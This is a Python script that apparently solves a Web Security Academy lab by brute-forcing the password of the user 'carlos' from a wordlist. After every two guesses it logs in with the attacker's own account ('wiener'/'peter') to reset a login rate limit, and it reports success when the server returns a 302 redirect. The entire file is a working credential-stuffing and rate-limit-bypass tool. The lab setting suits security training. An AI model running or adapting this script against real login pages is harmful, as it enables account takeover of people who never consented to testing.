#!/usr/bin/env python3
import requests

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"
DIM = "\033[2m"
RESET = "\033[0m"

BASE = "https://0a6e00b504357bda80949e8c007c0041.web-security-academy.net"
HACKER_CREDS = ('wiener', 'peter')


def brute_force():

    count = 0
    count_total = 0
    with open('passwords.txt') as passwords:
        for password in passwords:
            password = password.strip()

            if count == 2:
                payload = {
                    'username': HACKER_CREDS[0],
                    'password': HACKER_CREDS[1],
                }
                r = requests.post(
                    f'{BASE}/login',
                    data=payload,
                    allow_redirects=False,
                )
                count = 0
                print(f"{YELLOW}[RESET]{RESET} Rate-limit reset  "
                      f"{CYAN}CREDS -> {payload}{RESET}  "
                      f"status={DIM}{r.status_code}{RESET}")

            payload = {
                'username': 'carlos',
                'password': password,
            }
            r = requests.post(
                f'{BASE}/login',
                data=payload,
                allow_redirects=False,
            )

            print(f"{CYAN}[TRY]{RESET} #{count_total:<3} "
                  f"password={password:<20} "
                  f"status={DIM}{r.status_code}{RESET}")

            count += 1
            count_total += 1

            if r.status_code == 302:
                print(
                    f"{GREEN}{BOLD}[+] VALID PASSWORD FOUND: "
                    f"{password}{RESET}"
                )
                print(f"{GREEN}    status={r.status_code}{RESET}")
                return


if __name__ == "__main__":
    brute_force()
